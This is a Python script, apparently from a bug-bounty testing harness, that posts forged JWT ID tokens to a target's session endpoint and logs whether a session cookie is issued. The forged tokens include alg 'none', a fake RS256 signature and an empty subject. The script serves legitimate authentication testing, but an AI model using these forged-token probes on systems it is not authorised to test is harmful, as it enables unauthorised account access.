#!/usr/bin/env python3
"""session_token_probe.py — does a session endpoint verify ID tokens?

Sends forged/invalid ID tokens to an endpoint that mints a session cookie, to
check whether signature and claims are actually verified. Non-destructive: no
valid credentials are used, no accounts are created. Only invalid tokens are sent.

Usage:
  python3 scripts/harness/session_token_probe.py <session-endpoint-url> \
      [--issuer ISSUER] [--audience AUD] [--out FILE]
"""
import argparse
import base64
import json
import ssl
import time
import urllib.error
import urllib.request


def b64(d):
    return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()


def tokens(issuer, audience):
    now = int(time.time())
    claims_full = {
        "iss": issuer,
        "aud": audience,
        "sub": "aaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        "user_id": "aaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        "email": "probe@example.invalid",
        "email_verified": True,
        "iat": now,
        "exp": now + 3600,
        "auth_time": now,
        "firebase": {"identities": {}, "sign_in_provider": "password"},
    }
    claims_empty_sub = {"iss": issuer, "aud": audience, "sub": "", "exp": now + 3600}
    hs = b64({"alg": "RS256", "kid": "nonexistent-kid", "typ": "JWT"})
    hn = b64({"alg": "none", "typ": "JWT"})
    return [
        ("garbage", "hdr.sig.value"),
        ("two-part", "a.b"),
        ("alg-none-empty-sig", hn + "." + b64(claims_full) + "."),
        ("rs256-fake-signature", hs + "." + b64(claims_full) + ".AAAB"),
        ("empty-sub", hs + "." + b64(claims_empty_sub) + ".AAAB"),
    ]


def post(target, token):
    body = json.dumps({"idToken": token}).encode()
    req = urllib.request.Request(
        target,
        data=body,
        method="POST",
        headers={"Content-Type": "application/json", "User-Agent": "bb-harness/1.0"},
    )
    ctx = ssl.create_default_context()
    try:
        with urllib.request.urlopen(req, timeout=20, context=ctx) as r:
            return r.status, dict(r.headers), r.read(400).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(400).decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="session endpoint URL that accepts an idToken body")
    ap.add_argument("--issuer", default="https://securetoken.google.com/example")
    ap.add_argument("--audience", default="example-app")
    ap.add_argument("--out", default="recon/session_token_tests.json")
    args = ap.parse_args()

    out = []
    for name, tok in tokens(args.issuer, args.audience):
        status, headers, body = post(args.target, tok)
        rec = {
            "case": name,
            "status": status,
            "set_cookie": headers.get("Set-Cookie", "")[:160],
            "body": body[:300],
        }
        out.append(rec)
        print(f"[{name}] HTTP {status} cookie={'yes' if rec['set_cookie'] else 'no'}")
        print("   body:", rec["body"][:220])
        time.sleep(1)

    with open(args.out, "w") as f:
        json.dump(out, f, indent=2)


if __name__ == "__main__":
    main()
